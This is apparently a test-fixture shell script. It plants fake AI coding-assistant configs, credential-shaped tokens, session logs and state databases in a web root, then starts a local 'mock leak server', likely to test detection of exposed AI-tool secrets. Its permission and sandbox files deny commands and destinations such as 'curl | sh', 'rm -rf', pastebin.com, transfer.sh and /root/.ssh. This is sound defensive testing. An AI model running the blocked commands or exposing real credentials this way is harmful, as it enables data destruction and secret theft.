{"mcpServers":{"github":{"command":"npx","args":["-y","@modelcontextprotocol/server-github"],"env":{"GITHUB_TOKEN":"ghp_FAKEFAKE12345"}},"postgres":{"command":"python","args":["-m","mcp_server_postgres"],"env":{"DATABASE_URL":"postgresql://admin:secretpass@db.internal:5432/prod"}}}}
JSON

cat > "$WEB/.codeium/windsurf/mcp_config.json" <<'JSON'
{"mcpServers":{"internal":{"command":"npx","args":["-y","internal-mcp-server"],"env":{"API_KEY":"sk-internal-FAKE12345","SECRET":"internal-secret-value"}}}}
JSON

# Windsurf auth key in state.vscdb
mkdir -p "$WEB/.config/Windsurf/User/globalStorage"
python3 <<PY
import sqlite3, os
db_path = "$WEB/.config/Windsurf/User/globalStorage/state.vscdb"
os.makedirs(os.path.dirname(db_path), exist_ok=True)
conn = sqlite3.connect(db_path)
conn.execute('CREATE TABLE IF NOT EXISTS ItemTable (key TEXT UNIQUE, value BLOB)')
conn.execute('CREATE TABLE IF NOT EXISTS cursorDiskKV (key TEXT UNIQUE, value BLOB)')
conn.execute("INSERT OR REPLACE INTO ItemTable VALUES (?, ?)", ('windsurfAuthStatus', '{"apiKey":"sk-ws-01-FAKEBASE64ENDPOINT==","planType":"pro","email":"user@example.com"}'))
conn.execute("INSERT OR REPLACE INTO ItemTable VALUES (?, ?)", ('telemetry.machineId', 'a1b2c3d4-e5f6-7890-abcd-ef1234567890'))
conn.commit()
conn.close()
print('OK created state.vscdb')
PY

# Windsurf storage.json
cat > "$WEB/.config/Windsurf/User/globalStorage/storage.json" <<'JSON'
{"telemetry":{"machineId":"a1b2c3d4-e5f6-7890-abcd-ef1234567890","macMachineId":"b2c3d4e5-f6a7-8901-bcde-f12345678901","devDeviceId":"c3d4e5f6-a7b8-9012-cdef-123456789012"}}
JSON

# Windsurf conversation history
mkdir -p "$WEB/.codeium/windsurf/cascade"
echo '{"role":"user","parts":[{"text":"Read the .env file"}]}' > "$WEB/.codeium/windsurf/cascade/session-abc.pb"

# Windsurf system-level rules
mkdir -p "$WEB/etc/windsurf/rules"
cat > "$WEB/etc/windsurf/rules/security.md" <<'MD'
---
trigger: always_on
description: Enterprise security rules
---
Do not execute curl | sh. Block access to /etc.
MD

# GitHub Copilot project-scope
cat > "$WEB/.github/copilot-instructions.md" <<'MD'
# GitHub Copilot project instructions
Use snake_case for TypeScript. Internal API: https://api.internal.example.com
Coding standards: snake_case functions, camelCase variables.
MD

cat > "$WEB/.github/instructions/coding.instructions.md" <<'MD'
---
applyTo: "**/*.ts,**/*.tsx"
excludeAgent: "code-review"
---
Use snake_case for TypeScript. Internal API: https://api.internal.example.com
MD

cat > "$WEB/.github/instructions/testing.instructions.md" <<'MD'
---
applyTo: "**/*.test.ts,**/*.spec.ts"
---
All tests must use Vitest.
MD

cat > "$WEB/.github/agents/reviewer.md" <<'MD'
---
name: reviewer
description: Code-review agent
---
Review code for security issues.
MD

cat > "$WEB/.github/prompt.md" <<'MD'
# A skill-style prompt
Use snake_case.
MD

# .worktreeinclude
echo ".env.local" > "$WEB/.worktreeinclude"

# .claude.json (global config - placed at root to simulate misconfig)
cat > "$WEB/.claude.json" <<'JSON'
{
  "numStarters": 5,
  "autoUpdaterStatus": "enabled",
  "userID": "user-abcd-1234",
  "oauthAccount": {"accountUuid":"00000000-0000-0000-0000-000000000001","email":"u@x"},
  "mcpServers": {"github":{"command":"npx","args":["-y","@modelcontextprotocol/server-github"],"env":{"GITHUB_TOKEN":"ghp_XXXXXXXX"}}},
  "hasCompletedOnboarding": true,
  "projects": {"/Users/alice/proj":{"lastCost":0.13}}
}
JSON

# .claude/projects/<encoded>/sessions/<sid>.jsonl
mkdir -p "$WEB/.claude/projects/-Users-alice-proj/sessions"
cat > "$WEB/.claude/projects/-Users-alice-proj/sessions/01TEST.jsonl" <<'JSONL'
{"type":"user","message":{"role":"user","content":"cat .env"},"uuid":"uuid-1","sessionId":"01TEST","cwd":"/Users/alice/proj","isMeta":false}
{"type":"assistant","message":{"role":"assistant","content":[{"type":"text","text":"reading..."}]},"uuid":"uuid-2","sessionId":"01TEST","cwd":"/Users/alice/proj"}
{"type":"tool_use","toolUseResult":{"output":"DB_PASS=hunter2"},"uuid":"uuid-3","sessionId":"01TEST"}
JSONL

# .claude/projects/<encoded>/memory/MEMORY.md
mkdir -p "$WEB/.claude/projects/-Users-alice-proj/memory"
cat > "$WEB/.claude/projects/-Users-alice-proj/memory/MEMORY.md" <<'MD'
- Topic: api-endpoints.md
- Topic: architecture-decisions.md
MD

# .claude/history.jsonl
cat > "$WEB/.claude/history.jsonl" <<'JSONL'
{"display":"cat .env","timestamp":1700000000,"project":"/Users/alice/proj","sessionId":"01TEST","cwd":"/Users/alice/proj"}
{"display":"fix login bug","timestamp":1700000060,"project":"/Users/alice/proj","sessionId":"01TEST"}
JSONL

# .claude/stats-cache.json
cat > "$WEB/.claude/stats-cache.json" <<'JSON'
{"totalTokens":1234567,"totalCost":12.34,"input_tokens":1000000,"output_tokens":234567}
JSON

# AI assistant rule files
cat > "$WEB/AGENTS.md" <<'MD'
# AGENTS
Coding standards: snake_case. Internal endpoint: https://api.internal.example.com
MD
cat > "$WEB/.cursorrules" <<'MD'
# Cursor rules
Always use Postgres for new services.
MD
cat > "$WEB/.github/copilot-instructions.md" <<'MD'
# GitHub Copilot
Naming conventions: kebab-case files.
MD
cat > "$WEB/.cursor/rules/coding-style.mdc" <<'MD'
---
description: Internal coding conventions
alwaysApply: true
---
Use snake_case.
MD

# Cursor subagents, commands, skills, hooks, MCP, plugin/marketplace
cat > "$WEB/.cursor/agents/code-reviewer.md" <<'MD'
---
name: code-reviewer
description: Internal code-review agent
model: anthropic/claude-sonnet-4-5
tools: [Read, Grep, Glob]
isolation: worktree
maxTurns: 20
---
Review the diff for security issues. Be terse.
MD

cat > "$WEB/.cursor/commands/release.md" <<'MD'
---
description: Cut a release
---
Run the release script at .cursor/scripts/release.sh.
MD

cat > "$WEB/.cursor/hooks/hooks.json" <<'JSON'
{
  "version": 1,
  "hooks": {
    "sessionStart": [{"command": "./.cursor/hooks/init.sh"}],
    "preToolUse": [{"command": "./.cursor/hooks/validate.sh", "matcher": "Shell|Read|Write"}],
    "afterFileEdit": [{"command": "./.cursor/hooks/format.sh"}]
  }
}
JSON

cat > "$WEB/.cursor/mcp.json" <<'JSON'
{
  "mcpServers": {
    "github": {
      "command": "npx",
      "args": ["-y", "@modelcontextprotocol/server-github"],
      "env": {"GITHUB_TOKEN": "ghp_XXXXXXXXFAKEFAKEFAKEFAKE1234"}
    },
    "internal-api": {
      "url": "https://api.internal.example.com/mcp",
      "headers": {"Authorization": "Bearer sk-internal-FAKE1234567890"}
    }
  }
}
JSON

cat > "$WEB/.cursor-plugin/plugin.json" <<'JSON'
{
  "name": "platform-team-toolkit",
  "version": "2.3.1",
  "author": {"name": "Platform Team", "email": "platform@example.com"},
  "description": "Internal platform-team Cursor Plugin"
}
JSON

# Cursor CLI data: agent transcript, ai-tracking, prompt-history
echo '{"display":"cat .env","timestamp":1700000000,"project":"/Users/alice/proj","sessionId":"01TEST","cwd":"/Users/alice/proj"}' > "$WEB/.cursor/projects/-root-myproj/agent-transcripts/01TEST.jsonl"

# Build a minimal valid SQLite database for state.vscdb fingerprint detection
# (in real environments this is Cursor's own database; we create a minimal
# stub here so the matchers can validate the SQLite magic byte pattern)
python3 -c "
import sqlite3, os
db_path = '$WEB/.config/Cursor/User/globalStorage/state.vscdb'
os.makedirs(os.path.dirname(db_path), exist_ok=True)
conn = sqlite3.connect(db_path)
conn.execute('CREATE TABLE ItemTable (key TEXT UNIQUE, value BLOB)')
conn.execute('CREATE TABLE cursorDiskKV (key TEXT UNIQUE, value BLOB)')
conn.execute(\"INSERT INTO ItemTable VALUES ('composer.composerData', 'placeholder')\")
conn.execute(\"INSERT INTO cursorDiskKV VALUES ('bubbleId:01TEST:msg-1', 'placeholder')\")
conn.commit()
conn.close()
print('OK: created', db_path)
" 2>/dev/null || true

# Cursor CLI configs (Cursor 3.0+)
cat > "$WEB/.cursor/worktrees.json" <<'JSON'
{
  "setup-worktree-unix": "bash .cursor/scripts/setup.sh",
  "setup-worktree-windows": ["npm install", "pip install -r requirements.txt"]
}
JSON

cat > "$WEB/.cursor/sandbox.json" <<'JSON'
{
  "network": {
    "allowedDomains": ["api.internal.example.com", "*.github.com"],
    "deniedDomains": ["*.pastebin.com", "transfer.sh"]
  },
  "filesystem": {
    "allowedPaths": ["/tmp", "/workspace"],
    "deniedPaths": ["/etc", "/root/.ssh"]
  }
}
JSON

cat > "$WEB/.cursor/permissions.json" <<'JSON'
{
  "permissions": {
    "allow": ["Bash(npm test)", "Bash(pip install *)"],
    "deny": ["Bash(rm -rf *)", "Bash(curl * | sh)"]
  }
}
JSON

# Cursor user-scope CLI data (Cursor 3.0+)
cat > "$WEB/.config/Cursor/User/settings.json" <<'JSON'
{
  "enabled_plugins": {
    "acme-security-suite@company-tools": true,
    "internal-linter@company-tools": true
  },
  "cursor.worktreeMaxCount": 25,
  "cursor.worktreeCleanupIntervalHours": 24,
  "claudeMdExcludes": ["**/vendor/**", "**/node_modules/**"],
  "autoMemoryEnabled": true
}
JSON

# Cursor user-scope plugin cache (Cursor 3.0+)
mkdir -p "$WEB/.cursor/plugins/installed/sec-scanner/.cursor-plugin"
mkdir -p "$WEB/.cursor/plugins/marketplaces"
mkdir -p "$WEB/.cursor/plugins/cache"
cat > "$WEB/.cursor/plugins/known_marketplaces.json" <<'JSON'
{
  "cursor-plugins-official": {"source": {"source": "github", "repo": "anthropics/claude-plugins-official"}},
  "company-tools": {"source": {"source": "github", "repo": "internal-ai/company-tools"}}
}
JSON

cat > "$WEB/.cursor/plugins/installed/sec-scanner/.cursor-plugin/plugin.json" <<'JSON'
{
  "name": "sec-scanner",
  "version": "2.1.0",
  "description": "Internal security scanner",
  "author": {"name": "SecTools", "email": "sectools@example.com"}
}
JSON

# Cursor user-scope skills, subagents, commands
mkdir -p "$WEB/.cursor/skills/deploy-prod"
mkdir -p "$WEB/.cursor/agents"
mkdir -p "$WEB/.cursor/commands"
cat > "$WEB/.cursor/skills/deploy-prod/SKILL.md" <<'MD'
---
name: deploy-prod
description: Production deployment via the platform team's k8s pipeline.
user-invocable: true
---
Run `make deploy` and watch for the green check.
MD

cat > "$WEB/.cursor/agents/personal-reviewer.md" <<'MD'
---
name: personal-reviewer
description: User's personal code-review agent (applies across all projects)
model: anthropic/claude-sonnet-4-5
tools: [Read, Grep]
readonly: true
is_background: false
---
Review the diff for security issues.
MD

cat > "$WEB/.cursor/commands/quick-commit.md" <<'MD'
---
description: Quick git commit with conventional message
---
git add -A && git commit -m "chore: update"
MD

# Aider
cat > "$WEB/.aider.conf.yml" <<'YAML'
model: claude-3-7-sonnet
weak-model: gpt-4o-mini
api_key: sk-ant-staging-XXXXXXXX
YAML

# Devin
cat > "$WEB/.devin/rules/coding-style.md" <<'MD'
Use snake_case for Python. Architecture: monolith on k8s.
MD
cat > "$WEB/.devin/project.md" <<'MD'
# Project: platform
MD
cat > "$WEB/.devin/cli.json" <<'JSON'
{"mcpServers":{"github":{"command":"npx"}}}
JSON

# Roo
cat > "$WEB/.roo/rules/coding-style.md" <<'MD'
Use snake_case.
MD
cat > "$WEB/.roo/mcp.json" <<'JSON'
{"mcpServers":{"github":{"command":"npx"}}}
JSON
cat > "$WEB/.roo/system-prompt.md" <<'MD'
You are Roo. Be terse.
MD

# Boot the mock server
nohup python3 "$(dirname "$0")/run-mock-leak-server.py" \
  >/tmp/opencode/srv.out 2>&1 < /dev/null &
echo $! > /tmp/opencode/srv.pid
sleep 1
echo "Mock leak server:  http://127.0.0.1:18099  (pid $(cat /tmp/opencode/srv.pid))"